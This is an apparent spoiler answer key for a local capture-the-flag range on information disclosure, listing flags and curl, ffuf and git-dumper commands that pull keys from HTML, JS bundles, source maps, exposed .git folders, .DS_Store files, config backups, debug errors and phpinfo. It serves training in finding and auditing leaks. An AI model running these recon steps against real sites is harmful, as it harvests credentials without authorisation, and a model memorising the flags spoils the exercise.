# SOLUTIONS — leakhunt (information-disclosure range) · spoilers

All commands assume the app at `http://127.0.0.1:8080`.

| # | App | Intended leak | Flag |
|---|-----|---------------|------|
| 1 | LaunchPad | secret in HTML (comment / hidden / `window.__CONFIG__`) | `FLAG{leak_3b9f1c20}` |
| 2 | TaskFlow | API key + unlinked endpoint in the JS bundle | `FLAG{leak_7c42e0a9}` |
| 3 | CryptoWidget | endpoint + token in obfuscated JS | `FLAG{leak_a1d85f33}` |
| 4 | DashKit | source map leaks internal route + key | `FLAG{leak_2e6b94c7}` |
| 5 | DevBlog | exposed `.git`, secret in history | `FLAG{leak_9f0a3d51}` |
| 6 | StudioFiles | `.DS_Store` reveals an unlinked file | `FLAG{leak_5c71e8b4}` |
| 7 | LegacyPortal | `config.php.bak` served as text | `FLAG{leak_0d3a6f92}` |
| 8 | ShopCart | verbose error → internal endpoint | `FLAG{leak_e82b47c1}` |
| 9 | OpsHub | public `phpinfo()` leaks an env token | `FLAG{leak_4f70a9d2}` |

---

### 1 · LaunchPad — secrets in HTML
The rendered page is clean; the source isn't.
```bash
curl -s http://127.0.0.1:8080/u_htmlsecret/ | grep -iE 'todo|preview|key|__CONFIG__'
# -> previewPath "/u_htmlsecret/preview.php", betaKey "PV-9x3k7q"
curl 'http://127.0.0.1:8080/u_htmlsecret/preview.php?key=PV-9x3k7q'
```

### 2 · TaskFlow — secret in the JS bundle
```bash
curl -s http://127.0.0.1:8080/u_jsbundle/app.min.js | js-beautify -   # or prettier
# -> API_KEY "tf_live_8f2a4c90d1" and an unlinked /u_jsbundle/export.php?admin=1
curl -H 'x-api-key: tf_live_8f2a4c90d1' 'http://127.0.0.1:8080/u_jsbundle/export.php?admin=1'
```

### 3 · CryptoWidget — obfuscated JS
```bash
curl -s http://127.0.0.1:8080/u_obfuscated/widget.js
# _0x4e2[0] is base64, _0x4e2[1] is hex:
#   atob("L3Vfb2JmdXNjYXRlZC9kYXRhLnBocA==") = /u_obfuscated/data.php
#   "\x77\x67\x74..." = wgt_9a3f12c8
curl 'http://127.0.0.1:8080/u_obfuscated/data.php?t=wgt_9a3f12c8'
```

### 4 · DashKit — source map
```bash
curl -s http://127.0.0.1:8080/u_sourcemap/app.js | grep sourceMappingURL
curl -s http://127.0.0.1:8080/u_sourcemap/app.js.map | jq -r '.sourcesContent[]'
# -> INTERNAL_REPORT '/u_sourcemap/report.php', REPORT_KEY 'rk_2e6b94c7'
curl 'http://127.0.0.1:8080/u_sourcemap/report.php?key=rk_2e6b94c7'
```

### 5 · DevBlog — exposed .git
```bash
curl -s http://127.0.0.1:8080/u_gitexposed/.git/HEAD        # confirms it's exposed
git-dumper http://127.0.0.1:8080/u_gitexposed/.git ./loot
cd loot
git log --all --oneline                                      # two commits
git log --all -p | grep -i flag                              # DB_PASS in the first commit
# or: git show <first-commit>:config.php
```

### 6 · StudioFiles — .DS_Store
```bash
curl -s http://127.0.0.1:8080/u_dsstore/.DS_Store -o DS_Store
python3 -c "from ds_store import DSStore; [print(e.filename) for e in DSStore.open('DS_Store','r')]"
# -> _bk_report_final.txt (not shown on the page)
curl http://127.0.0.1:8080/u_dsstore/_bk_report_final.txt
```

### 7 · LegacyPortal — config backup
```bash
# fuzz for a backup of config.php
ffuf -u http://127.0.0.1:8080/u_backups/config.phpFUZZ -w <(printf '.bak\n~\n.old\n.save\n.swp\n')
curl http://127.0.0.1:8080/u_backups/config.php.bak          # served as text -> db_password = flag
```

### 8 · ShopCart — verbose error
```bash
curl 'http://127.0.0.1:8080/u_verbose/api.php?id[]=1'        # array breaks it -> debug dump
# dump leaks: internal_report '/u_verbose/internal.php', report_token 'dbg_7c19aa'
curl 'http://127.0.0.1:8080/u_verbose/internal.php?key=dbg_7c19aa'
```

### 9 · OpsHub — public phpinfo
```bash
curl -s http://127.0.0.1:8080/u_phpinfo/info.php | grep OPS_INTERNAL_TOKEN
# -> OPS_INTERNAL_TOKEN = ops_a93f12c8  (in the $_ENV / Environment table)
curl 'http://127.0.0.1:8080/u_phpinfo/internal.php?token=ops_a93f12c8'
```

---

**After dumping the .git (lab 5)**, practise the audit workflow from the reference:
`git log --all -S '<string>'` / `-G '<regex>'` (pickaxe), `git stash list`, `git reflog --all`,
`git fsck --unreachable`, and sweep it with `gitleaks dir ./loot` / `trufflehog filesystem ./loot --only-verified`.
